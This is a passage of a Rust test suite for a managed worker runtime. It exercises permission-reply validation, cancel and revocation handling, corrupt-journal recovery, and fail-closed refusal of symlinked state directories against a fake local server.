        permission.selected_option_id = Some(" allow/once ".to_string());
    })
    .is_err());
}

#[test]
fn managed_permission_reply_rejects_resolved_without_selection() {
    assert!(validate_permission_fixture(|permission| {
        permission.state = "resolved".to_string();
    })
    .is_err());
}

#[test]
fn managed_permission_reply_rejects_foreign_or_trimmed_option() {
    for option in ["unknown-option", "allow/once"] {
        assert!(validate_permission_fixture(|permission| {
            permission.state = "resolved".to_string();
            permission.selected_option_id = Some(option.to_string());
        })
        .is_err());
    }
}

struct ReleaseFixtureReply(Arc<(Mutex<bool>, std::sync::Condvar)>);

impl Drop for ReleaseFixtureReply {
    fn drop(&mut self) {
        *self.0 .0.lock().unwrap() = true;
        self.0 .1.notify_all();
    }
}

enum PermissionWaiterCase {
    Dropped,
    Storage,
    Abandoned,
    Cancelled,
}

async fn assert_permission_waiter_cleanup(case: PermissionWaiterCase) {
    let dir = tempfile::tempdir().unwrap();
    let task = assignment(json!({}));
    accept(dir.path(), &task).unwrap();
    mark_launched(dir.path(), &task.task_id).unwrap();
    let prompt: ExecutionPermissionPrompt =
        serde_json::from_value(permission_reply_fixture()["permission"]["prompt"].clone()).unwrap();
    let release = Arc::new((Mutex::new(false), std::sync::Condvar::new()));
    let release_h = release.clone();
    let (entered, reached) = oneshot::channel();
    let entered = Mutex::new(Some(entered));
    let fail_request = matches!(case, PermissionWaiterCase::Storage);
    let server = FakeServer::start(Arc::new(move |path, body| {
        assert_eq!(path, "/api/endpoints/worker/permission");
        if let Some(entered) = entered.lock().unwrap().take() {
            let _ = entered.send(());
        }
        let mut ready = release_h.0.lock().unwrap();
        while !*ready {
            ready = release_h.1.wait(ready).unwrap();
        }
        if fail_request {
            (503, json!({"ok": false, "code": "fixture_pressure"}))
        } else {
            (200, pending_permission_reply(body))
        }
    }));
    let guard = ReleaseFixtureReply(release);
    let transport = super::transport::ManagedTransport::new_development(
        &server.origin,
        Some("mdc_synthetic_permission_fixture"),
        None,
    )
    .unwrap();
    let waiters = Rc::new(std::cell::RefCell::new(std::collections::HashMap::new()));
    let (cancel, _receiver) = tokio::sync::watch::channel(false);
    let mut waiting = Box::pin(super::runtime::request_permission_lane(
        dir.path().to_path_buf(),
        waiters.clone(),
        transport,
        task.clone(),
        prompt,
        cancel.clone(),
        1,
    ));
    tokio::select! {
        result = &mut waiting => panic!("Permission wait ended before the held reply: {result:?}"),
        reached = reached => reached.unwrap(),
    }
    assert_eq!(waiters.borrow().len(), 1);
    match case {
        PermissionWaiterCase::Dropped => {
            waiters.borrow_mut().clear();
            let error = waiting
                .await
                .expect_err("A lost waiter is not user cancellation.");
            assert_eq!(error.code, "managed_permission_waiter_lost");
        }
        PermissionWaiterCase::Storage => {
            let path = managed_dir(dir.path()).join("journal").join(format!(
                "{}.json",
                crate::b64::b64u_encode(task.task_id.as_bytes()),
            ));
            crate::private_fs::private_write_atomic(&path, b"{").unwrap();
            drop(guard);
            assert!(waiting.await.is_err());
            assert_eq!(std::fs::read(path).unwrap(), b"{");
        }
        PermissionWaiterCase::Abandoned => drop(waiting),
        PermissionWaiterCase::Cancelled => {
            cancel.send_replace(true);
            assert_eq!(
                waiting.await.unwrap(),
                ExecutionPermissionResolution::Cancelled
            );
        }
    }
    assert!(waiters.borrow().is_empty());
}

#[tokio::test]
async fn managed_permission_waiter_loss_is_not_user_cancellation() {
    assert_permission_waiter_cleanup(PermissionWaiterCase::Dropped).await;
}

#[tokio::test]
async fn managed_permission_waiter_storage_failure_cleans_registration() {
    assert_permission_waiter_cleanup(PermissionWaiterCase::Storage).await;
}

#[tokio::test]
async fn managed_permission_waiter_abandoned_future_cleans_registration() {
    assert_permission_waiter_cleanup(PermissionWaiterCase::Abandoned).await;
}

#[tokio::test]
async fn managed_permission_waiter_explicit_cancel_cleans_registration() {
    assert_permission_waiter_cleanup(PermissionWaiterCase::Cancelled).await;
}

#[tokio::test]
async fn managed_permission_poll_rejects_foreign_option_and_lease() {
    let dir = tempfile::tempdir().unwrap();
    let mut task = assignment(json!({"prompt": "synthetic permission"}));
    task.capability_id = "cap.agent".to_string();
    let assignment_json = serde_json::to_value(task).unwrap();
    let request = Arc::new(Mutex::new(None::<Value>));
    let observed = Arc::new(Mutex::new(Vec::<Vec<String>>::new()));
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let assigned = std::sync::atomic::AtomicBool::new(false);
    let delivered = std::sync::atomic::AtomicBool::new(false);
    let request_h = request.clone();
    let observed_h = observed.clone();
    let completed_h = completed.clone();
    let server = FakeServer::start(Arc::new(move |path, body| match path {
        "/api/endpoints/worker/catalog" | "/api/endpoints/worker/event" => {
            (200, json!({"ok": true}))
        }
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/permission" => {
            *request_h.lock().unwrap() = Some(body.clone());
            (200, pending_permission_reply(body))
        }
        "/api/endpoints/worker/poll" => {
            let assignments = if assigned.swap(true, std::sync::atomic::Ordering::SeqCst) {
                vec![]
            } else {
                vec![assignment_json.clone()]
            };
            let mut resolutions = vec![];
            if let Some(permission) = request_h.lock().unwrap().as_ref() {
                let acknowledgements: Vec<String> = body["acknowledgedPermissionIds"]
                    .as_array()
                    .unwrap()
                    .iter()
                    .map(|id| id.as_str().unwrap().to_string())
                    .collect();
                let mut observed = observed_h.lock().unwrap();
                let stage = observed.len();
                observed.push(acknowledgements.clone());
                let id = permission["permissionId"].as_str().unwrap();
                if acknowledgements.iter().any(|ack| ack == id) {
                    delivered.store(true, std::sync::atomic::Ordering::SeqCst);
                }
                if !delivered.load(std::sync::atomic::Ordering::SeqCst) {
                    resolutions.push(json!({
                        "permissionId": id,
                        "taskId": permission["taskId"],
                        "leaseId": if stage == 1 { json!("lease_foreign") } else { permission["leaseId"].clone() },
                        "leaseSeq": permission["leaseSeq"],
                        "resolution": {"selectedOptionId": if stage == 0 { " allow " } else { "allow" }},
                    }));
                }
            }
            (
                200,
                poll_body(json!(assignments), json!([]), json!(resolutions)),
            )
        }
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.agent"))
        }
        _ => (404, json!({})),
    }));
    let mut config = config_at(dir.path(), &server.origin);
    config.agent_profiles = vec![ManagedAgentSpec {
        capability_id: "cap.agent".to_string(),
        profile_id: "profile.fake".to_string(),
        label: "Fixture".to_string(),
        revision: 1,
        enabled: true,
    }];
    let runtime = runtime(dir.path(), &config).with_agent_directory(Rc::new(FakeDirectory {
        executor: Rc::new(FakeAgentExecutor {
            permission_reply: Arc::new(Mutex::new(None)),
            prompt_seen: Arc::new(Mutex::new(None)),
            cwd_seen: Arc::new(Mutex::new(None)),
            progress_seen: Arc::new(Mutex::new(Vec::new())),
            stop_reason: "end_turn",
            cleanup_complete: true,
        }),
    }));
    let stop = runtime.stop_handle();
    tokio::task::LocalSet::new()
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty()
                    && observed.lock().unwrap().iter().any(|acks| !acks.is_empty())
                {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
    let observed = observed.lock().unwrap();
    assert!(observed.len() >= 4);
    assert!(observed[1].is_empty());
    assert!(observed[2].is_empty());
    assert!(observed[3..].iter().any(|acks| acks.len() == 1));
    let outcomes = completed.lock().unwrap();
    assert_eq!(outcomes.len(), 1);
    assert_eq!(outcomes[0]["state"], json!("succeeded"));
    assert_eq!(
        outcomes[0]["result"]["stdout"]["preview"],
        json!("agent-finished:allow")
    );
}

#[derive(Clone, Copy)]
enum CancelControlCase {
    StopWithRetry,
    HeldPoll,
    SameDelivery,
    KnownResult,
    ForeignLease,
}

async fn assert_cancel_control(case: CancelControlCase) {
    let dir = tempfile::tempdir().unwrap();
    let marker = dir.path().join("cancelled-effect.txt");
    let task = assignment(json!({}));
    if matches!(case, CancelControlCase::KnownResult) {
        accept(dir.path(), &task).unwrap();
        record_outcome(
            dir.path(),
            &task.task_id,
            ManagedTaskOutcome {
                task_id: task.task_id.clone(),
                lease_id: task.lease_id.clone(),
                lease_seq: task.lease_seq,
                state: ManagedTaskOutcomeState::Succeeded,
                result: json!({"synthetic": "known"}),
                error_code: None,
            },
        )
        .unwrap();
    }
    let failures = if matches!(
        case,
        CancelControlCase::StopWithRetry | CancelControlCase::HeldPoll
    ) {
        3
    } else {
        0
    };
    let hooks = super::test_hooks::install(dir.path(), &task.task_id);
    hooks.outcome_write.fail_next(failures);
    let stop: Arc<Mutex<Option<Arc<std::sync::atomic::AtomicBool>>>> = Arc::new(Mutex::new(None));
    let stop_h = stop.clone();
    let polls = std::sync::atomic::AtomicUsize::new(0);
    let release = Arc::new((Mutex::new(false), std::sync::Condvar::new()));
    let release_h = release.clone();
    let (entered, reached) = oneshot::channel();
    let entered = Mutex::new(Some(entered));
    let task_h = task.clone();
    // The queued-but-never-launched record is journaled while the runtime
    // owns the device — inside the first poll handler, so the startup
    // reconciliation has already run and the cancel control in the same
    // response lands on a live-era accepted record.
    let accept_dir = dir.path().to_path_buf();
    let accept_task = task.clone();
    let stage_accept = !matches!(case, CancelControlCase::SameDelivery);
    let server = FakeServer::start(Arc::new(move |path, body| match path {
        "/api/endpoints/worker/catalog" | "/api/endpoints/worker/event" => {
            (200, json!({"ok": true}))
        }
        "/api/endpoints/worker/poll" => {
            let n = polls.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            if n == 0 && stage_accept {
                accept(&accept_dir, &accept_task).unwrap();
            }
            if n == 1 && matches!(case, CancelControlCase::HeldPoll) {
                let _ = entered.lock().unwrap().take().unwrap().send(());
                let mut ready = release_h.0.lock().unwrap();
                while !*ready {
                    ready = release_h.1.wait(ready).unwrap();
                }
            }
            if n == 0 && !matches!(case, CancelControlCase::HeldPoll) {
                stop_h
                    .lock()
                    .unwrap()
                    .as_ref()
                    .unwrap()
                    .store(true, std::sync::atomic::Ordering::SeqCst);
            }
            let controls = if n == 0 {
                vec![serde_json::to_value(ManagedPollControl {
                    kind: "cancel".to_string(),
                    task_id: task_h.task_id.clone(),
                    lease_id: if matches!(case, CancelControlCase::ForeignLease) {
                        "lease_foreign".to_string()
                    } else {
                        task_h.lease_id.clone()
                    },
                    lease_seq: task_h.lease_seq,
                })
                .unwrap()]
            } else {
                vec![]
            };
            let assignments = if n == 0 && matches!(case, CancelControlCase::SameDelivery) {
                vec![serde_json::to_value(&task_h).unwrap()]
            } else {
                vec![]
            };
            (
                200,
                poll_body(json!(assignments), json!(controls), json!([])),
            )
        }
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/complete" => (200, ack_view(body, "cap.child")),
        _ => (404, json!({})),
    }));
    let guard = ReleaseFixtureReply(release);
    let mut config = config_at(dir.path(), &server.origin);
    let mut command = command_spec("marker");
    command.working_dir = Some(dir.path().to_string_lossy().into_owned());
    command.env.insert(
        "MANAGED_MARKER_PATH".to_string(),
        marker.display().to_string(),
    );
    config.commands = vec![command];
    let runtime = runtime(dir.path(), &config);
    let stop_handle = runtime.stop_handle();
    *stop.lock().unwrap() = Some(stop_handle.clone());
    tokio::task::LocalSet::new()
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            if matches!(case, CancelControlCase::HeldPoll) {
                tokio::time::timeout(std::time::Duration::from_secs(8), reached)
                    .await
                    .unwrap()
                    .unwrap();
                for _ in 0..800 {
                    if load_record(dir.path(), &task.task_id)
                        .unwrap()
                        .unwrap()
                        .outcome
                        .is_some()
                    {
                        break;
                    }
                    tokio::time::sleep(std::time::Duration::from_millis(10)).await;
                }
                assert!(
                    hooks
                        .outcome_write
                        .observed
                        .load(std::sync::atomic::Ordering::SeqCst)
                        > 0
                );
                assert_eq!(
                    load_record(dir.path(), &task.task_id)
                        .unwrap()
                        .unwrap()
                        .outcome
                        .unwrap()
                        .state,
                    ManagedTaskOutcomeState::Cancelled,
                );
                stop_handle.store(true, std::sync::atomic::Ordering::SeqCst);
            }
            drop(guard);
            tokio::time::timeout(std::time::Duration::from_secs(8), handle)
                .await
                .unwrap()
                .unwrap()
                .unwrap();
        })
        .await;
    if failures > 0 {
        assert!(
            hooks
                .outcome_write
                .observed
                .load(std::sync::atomic::Ordering::SeqCst)
                > 0
        );
    }
    let record = load_record(dir.path(), &task.task_id).unwrap().unwrap();
    match case {
        CancelControlCase::ForeignLease => assert!(record.outcome.is_none()),
        CancelControlCase::KnownResult => {
            let outcome = record.outcome.unwrap();
            assert_eq!(outcome.state, ManagedTaskOutcomeState::Succeeded);
            assert_eq!(outcome.result, json!({"synthetic": "known"}));
        }
        _ => assert_eq!(
            record.outcome.unwrap().state,
            ManagedTaskOutcomeState::Cancelled
        ),
    }
    assert!(server.hits("/api/endpoints/worker/start").is_empty());
    assert!(!marker.exists());
    assert_eq!(
        hooks
            .outcome_write
            .observed
            .load(std::sync::atomic::Ordering::SeqCst),
        failures
    );
}

#[tokio::test]
async fn managed_cancel_control_retries_settlement_before_stop() {
    assert_cancel_control(CancelControlCase::StopWithRetry).await;
}

#[tokio::test]
async fn managed_cancel_control_settles_while_poll_is_withheld() {
    assert_cancel_control(CancelControlCase::HeldPoll).await;
}

#[tokio::test]
async fn managed_cancel_control_same_delivery_never_starts_assignment() {
    assert_cancel_control(CancelControlCase::SameDelivery).await;
}

#[tokio::test]
async fn managed_cancel_control_preserves_known_result() {
    assert_cancel_control(CancelControlCase::KnownResult).await;
}

#[tokio::test]
async fn managed_cancel_control_ignores_foreign_lease() {
    assert_cancel_control(CancelControlCase::ForeignLease).await;
}

/// Definitive revocation closes admission and cancels live work; the
/// durable outcome survives even though every later call is denied.
#[tokio::test]
async fn managed_revocation_cancels_live_work_and_preserves_journal() {
    let dir = tempfile::tempdir().unwrap();
    let pid_file = dir.path().join("descendant.pid");
    let mut config = config_at(dir.path(), "");
    let mut spec = command_spec("tree");
    spec.working_dir = Some(dir.path().to_string_lossy().into_owned());
    spec.env.insert(
        "MANAGED_PID_FILE".to_string(),
        pid_file.display().to_string(),
    );
    config.commands = vec![spec];

    let revoke = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let revoke_h = revoke.clone();
    let polls = std::sync::atomic::AtomicUsize::new(0);
    let assignment_json = serde_json::to_value(assignment(json!({"x": 1}))).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, _body: &Value| {
        if revoke_h.load(std::sync::atomic::Ordering::SeqCst) {
            return (
                403,
                json!({"ok": false, "code": "endpoint_revoked", "error": "revoked"}),
            );
        }
        match path {
            "/api/endpoints/worker/catalog" | "/api/endpoints/worker/event" => {
                (200, json!({"ok": true}))
            }
            "/api/endpoints/worker/poll" => {
                let n = polls.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                let assignments = if n == 0 {
                    vec![assignment_json.clone()]
                } else {
                    vec![]
                };
                (200, poll_body(json!(assignments), json!([]), json!([])))
            }
            "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
            _ => (404, json!({})),
        }
    }));
    config.server_origin = server.origin.clone();

    let runtime = runtime(dir.path(), &config);
    tokio::task::LocalSet::new()
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if pid_file.exists() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            assert!(pid_file.exists(), "the descendant must be running");
            let pid: u32 = std::fs::read_to_string(&pid_file)
                .unwrap()
                .trim()
                .parse()
                .unwrap();
            revoke.store(true, std::sync::atomic::Ordering::SeqCst);
            // Revocation itself stops the runtime — no external stop handle.
            tokio::time::timeout(std::time::Duration::from_secs(8), handle)
                .await
                .unwrap()
                .unwrap()
                .unwrap();
            assert!(!pid_is_alive(pid), "descendant {pid} must be terminated");
        })
        .await;

    let record = load_record(dir.path(), "task_00000000000000000001")
        .unwrap()
        .unwrap();
    assert_eq!(record.state, "resolved");
    let outcome = record.outcome.unwrap();
    assert_eq!(outcome.state, ManagedTaskOutcomeState::Cancelled);
}

/// A corrupt pending-ACK file pauses admission but never kills polling or
/// live work — the bytes stay on disk untouched until repaired.
#[tokio::test]
async fn managed_pending_ack_read_failure_pauses_admission_preserving_bytes() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.mailbox.poll_interval_ms = Some(1_000);
    config.commands = vec![command_spec("cat")];
    let journal_dir = managed_dir(dir.path()).join("journal");
    std::fs::create_dir_all(&journal_dir).unwrap();
    let ack_path = journal_dir.join("pending-acks.json");
    std::fs::write(&ack_path, b"{").unwrap();

    let batch_sizes = Arc::new(Mutex::new(Vec::<u64>::new()));
    let batch_sizes_h = batch_sizes.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let assignment_json = serde_json::to_value(assignment(json!({"x": 1}))).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" | "/api/endpoints/worker/event" => {
            (200, json!({"ok": true}))
        }
        "/api/endpoints/worker/poll" => {
            let batch_size = body["batchSize"].as_u64().unwrap_or(0);
            batch_sizes_h.lock().unwrap().push(batch_size);
            let assignments = if batch_size > 0 {
                vec![assignment_json.clone()]
            } else {
                vec![]
            };
            (200, poll_body(json!(assignments), json!([]), json!([])))
        }
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.child"))
        }
        _ => (404, json!({})),
    }));
    config.server_origin = server.origin.clone();

    let runtime = runtime(dir.path(), &config);
    let stop = runtime.stop_handle();
    tokio::task::LocalSet::new()
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            // Corrupt file: several control-only polls, no admission, no crash.
            for _ in 0..800 {
                if batch_sizes.lock().unwrap().len() >= 3 {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            {
                let observed = batch_sizes.lock().unwrap();
                assert!(observed.len() >= 3);
                assert!(observed.iter().all(|size| *size == 0));
            }
            assert_eq!(std::fs::read(&ack_path).unwrap(), b"{");
            // Repair: admission reopens and the task runs end to end.
            std::fs::write(&ack_path, b"[]").unwrap();
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            assert_eq!(completed.lock().unwrap().len(), 1);
            assert_eq!(completed.lock().unwrap()[0]["state"], json!("succeeded"));
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
}

/// A pre-existing symlink at the managed root itself is refused — the
/// runtime must fail closed instead of writing private state through it.
fn pid_is_alive(pid: u32) -> bool {
    #[cfg(unix)]
    {
        unsafe { libc::kill(pid as i32, 0) == 0 }
    }
    #[cfg(windows)]
    {
        for _ in 0..10 {
            let out = std::process::Command::new("tasklist.exe")
                .args(["/FI", &format!("PID eq {pid}"), "/FO", "CSV", "/NH"])
                .output();
            match out {
                Ok(res) => {
                    let s = String::from_utf8_lossy(&res.stdout);
                    if !s.contains(&format!(",\"{pid}\",")) {
                        return false;
                    }
                }
                Err(_) => return false,
            }
            std::thread::sleep(std::time::Duration::from_millis(25));
        }
        true
    }
}

fn try_symlink_dir(src: &std::path::Path, dst: &std::path::Path) -> bool {
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(src, dst).unwrap();
        true
    }
    #[cfg(windows)]
    {
        match std::os::windows::fs::symlink_dir(src, dst) {
            Ok(()) => true,
            Err(e) if e.raw_os_error() == Some(1314) => false,
            Err(e) => panic!("symlink_dir failed: {e}"),
        }
    }
}

fn try_symlink_file(src: &std::path::Path, dst: &std::path::Path) -> bool {
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(src, dst).unwrap();
        true
    }
    #[cfg(windows)]
    {
        match std::os::windows::fs::symlink_file(src, dst) {
            Ok(()) => true,
            Err(e) if e.raw_os_error() == Some(1314) => false,
            Err(e) => panic!("symlink_file failed: {e}"),
        }
    }
}

#[test]
fn managed_symlink_managed_dir_fails_closed() {
    let dir = tempfile::tempdir().unwrap();
    let foreign = dir.path().join("foreign");
    std::fs::create_dir(&foreign).unwrap();
    if !try_symlink_dir(&foreign, &managed_dir(dir.path())) {
        return;
    }
    let config = config_at(dir.path(), "http://127.0.0.1:9");
    assert!(ManagedRuntime::new_development(
        dir.path(),
        config,
        "mdc_0123456789abcdef0123456789abcdef",
    )
    .is_err());
}

/// A symlinked journal directory fails closed even when the managed root
/// itself is a real directory.
#[test]
fn managed_symlink_journal_dir_fails_closed() {
    let dir = tempfile::tempdir().unwrap();
    let foreign = dir.path().join("foreign");
    std::fs::create_dir_all(&foreign).unwrap();
    std::fs::create_dir_all(managed_dir(dir.path())).unwrap();
    if !try_symlink_dir(&foreign, &managed_dir(dir.path()).join("journal")) {
        return;
    }
    let config = config_at(dir.path(), "http://127.0.0.1:9");
    assert!(ManagedRuntime::new_development(
        dir.path(),
        config,
        "mdc_0123456789abcdef0123456789abcdef",
    )
    .is_err());
}

/// A symlinked per-task spool directory must never receive output — the
/// foreign target stays untouched.
#[tokio::test]
async fn managed_symlink_spool_dir_fails_closed_preserving_target() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("cat")];
    let task = assignment(json!({"x": 1}));
    let assignment_json = serde_json::to_value(&task).unwrap();
    let foreign = dir.path().join("foreign-spool");
    std::fs::create_dir_all(managed_dir(dir.path()).join("spool")).unwrap();
    std::fs::create_dir_all(&foreign).unwrap();
    if !try_symlink_dir(
        &foreign,
        &managed_dir(dir.path())
            .join("spool")
            .join(crate::b64::b64u_encode(task.task_id.as_bytes())),
    ) {
        return;
    }
    let outcomes = Arc::new(Mutex::new(Vec::<Value>::new()));
    let outcomes_h = outcomes.clone();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" | "/api/endpoints/worker/event" => {
            (200, json!({"ok": true}))
        }
        "/api/endpoints/worker/poll" => {
            let assignments = match body["batchSize"].as_u64() {
                Some(0) => vec![],
                _ => vec![assignment_json.clone()],
            };
            (200, poll_body(json!(assignments), json!([]), json!([])))
        }
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/complete" => {
            outcomes_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.child"))
        }
        _ => (404, json!({})),
    }));
    config.server_origin = server.origin.clone();

    let runtime = runtime(dir.path(), &config);
    let stop = runtime.stop_handle();
    tokio::task::LocalSet::new()
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if !outcomes.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
    assert!(!foreign.join("stdout").exists());
    let outcomes = outcomes.lock().unwrap();
    assert_eq!(outcomes.len(), 1);
    assert_ne!(outcomes[0]["state"], json!("succeeded"));
}

/// A record accepted before a crash but never launched is settled as a
/// failed outcome at startup — never silently stranded waiting for a
/// server redelivery, and never replayed.
#[tokio::test]
async fn managed_startup_sweeps_accepted_record_as_failed() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("cat")];
    let a = assignment(json!({"x": 1}));
    // Crash after durable intent but before launch — the effect provably
    // never ran.
    super::journal::accept(dir.path(), &a).unwrap();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" | "/api/endpoints/worker/event" => {
            (200, json!({"ok": true}))
        }
        "/api/endpoints/worker/poll" => (200, poll_body(json!([]), json!([]), json!([]))),
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.child"))
        }
        _ => (404, json!({})),
    }));
    config.server_origin = server.origin.clone();

    let runtime = runtime(dir.path(), &config);
    let stop = runtime.stop_handle();
    tokio::task::LocalSet::new()
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
    let completed = completed.lock().unwrap();
    assert_eq!(completed.len(), 1);
    assert_eq!(completed[0]["state"], json!("failed"));
}

/// A symlinked config file is refused — the loader never follows it.
#[test]
fn managed_config_symlink_refused() {
    let dir = tempfile::tempdir().unwrap();
    let outside = dir.path().join("outside-config.json");
    let mut valid = config_at(dir.path(), "https://example.test");
    valid.credential_ref = Some("meshrix.managed-endpoint.credential.valid".to_string());
    std::fs::write(&outside, serde_json::to_vec_pretty(&valid).unwrap()).unwrap();
    std::fs::create_dir_all(managed_dir(dir.path())).unwrap();
    if !try_symlink_file(
        &outside,
        &managed_dir(dir.path()).join("managed.config.json"),
    ) {
        return;
    }
    assert!(load_managed_config(dir.path()).is_err());
    assert!(
        std::fs::symlink_metadata(managed_dir(dir.path()).join("managed.config.json"))
            .unwrap()
            .file_type()
            .is_symlink()
    );
}

/// A symlinked pending-ACK file is refused — the target stays untouched.
#[test]
fn managed_pending_acks_symlink_refused() {
    let dir = tempfile::tempdir().unwrap();
    let outside = dir.path().join("outside-acks.json");
    std::fs::write(&outside, b"[]").unwrap();
    let journal_dir = managed_dir(dir.path()).join("journal");
    std::fs::create_dir_all(&journal_dir).unwrap();
    if !try_symlink_file(&outside, &journal_dir.join("pending-acks.json")) {
        return;
    }
    assert!(super::journal::pending_ack_batch(dir.path()).is_err());
    assert_eq!(std::fs::read(&outside).unwrap(), b"[]");
}

struct PanickingAgentExecutor {
    attempts: Arc<std::sync::atomic::AtomicUsize>,
}

impl AgentExecutor for PanickingAgentExecutor {
    fn summary(&self) -> crate::agent::execution::AgentExecutionSummary {
        crate::agent::execution::AgentExecutionSummary {
            id: "profile.fake".to_string(),
            display_name: "Interrupted fixture".to_string(),
            description: None,
            enabled: true,
            detected: None,
            transport: None,
        }
    }

    fn start(
        &self,
        _operation_id: &str,
        _prompt: &str,
        _model: Option<String>,
        _effort: Option<String>,
        _cwd: Option<PathBuf>,
        _resume: Option<String>,
        _handlers: ExecutionHandlers,
    ) -> Execution {
        self.attempts
            .fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        panic!("Synthetic executor interruption.");
    }
}

async fn assert_reconciled_failure(launched: bool, write_failures: usize, intent_failure: bool) {
    let dir = tempfile::tempdir().unwrap();
    let marker = dir.path().join("effect.txt");
    let mut task = assignment(if launched {
        json!({"prompt": "fixture"})
    } else {
        json!({})
    });
    let capability = if launched { "cap.agent" } else { "cap.child" };
    task.capability_id = capability.to_string();
    let offered = std::sync::atomic::AtomicBool::new(false);
    let starts = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let starts_h = starts.clone();
    let stop: Arc<Mutex<Option<Arc<std::sync::atomic::AtomicBool>>>> = Arc::new(Mutex::new(None));
    let stop_h = stop.clone();
    let offered_task = task.clone();
    let server = FakeServer::start(Arc::new(move |path, body| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            let assignments = if body["batchSize"].as_u64().unwrap_or(0) > 0
                && !offered.swap(true, std::sync::atomic::Ordering::SeqCst)
            {
                if intent_failure {
                    stop_h
                        .lock()
                        .unwrap()
                        .as_ref()
                        .unwrap()
                        .store(true, std::sync::atomic::Ordering::SeqCst);
                }
                vec![offered_task.clone()]
            } else {
                vec![]
            };
            (
                200,
                json!({
                    "protocol": MANAGED_ENDPOINT_PROTOCOL,
                    "assignments": assignments,
                    "controls": [],
                    "permissionResolutions": [],
                }),
            )
        }
        "/api/endpoints/worker/start" => {
            starts_h.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            stop_h
                .lock()
                .unwrap()
                .as_ref()
                .unwrap()
                .store(true, std::sync::atomic::Ordering::SeqCst);
            let mut response = start_ok("task_00000000000000000001");
            response["authorized"] = json!(launched);
            (200, response)
        }
        "/api/endpoints/worker/event" => {
            (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
        }
        "/api/endpoints/worker/complete" => (200, ack_view(body, capability)),
        _ => (404, json!({})),
    }));
    let mut config = config_at(dir.path(), &server.origin);
    let attempts = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let hooks = super::test_hooks::install(dir.path(), &task.task_id);
    hooks.intent_write.fail_next(usize::from(intent_failure));
    hooks.outcome_write.fail_next(write_failures);
    let runtime = if launched {
        config.agent_profiles = vec![ManagedAgentSpec {
            capability_id: capability.to_string(),
            profile_id: "profile.fake".to_string(),
            label: "Fixture".to_string(),
            revision: 1,
            enabled: true,
        }];
        runtime(dir.path(), &config).with_agent_directory(Rc::new(FakeDirectory {
            executor: Rc::new(PanickingAgentExecutor {
                attempts: attempts.clone(),
            }),
        }))
    } else {
        let mut command = command_spec("marker");
        command.working_dir = Some(dir.path().to_string_lossy().into_owned());
        command.env.insert(
            "MANAGED_MARKER_PATH".to_string(),
            marker.display().to_string(),
        );
        config.commands = vec![command];
        runtime(dir.path(), &config)
    };
    *stop.lock().unwrap() = Some(runtime.stop_handle());
    tokio::time::timeout(std::time::Duration::from_secs(8), runtime.run())
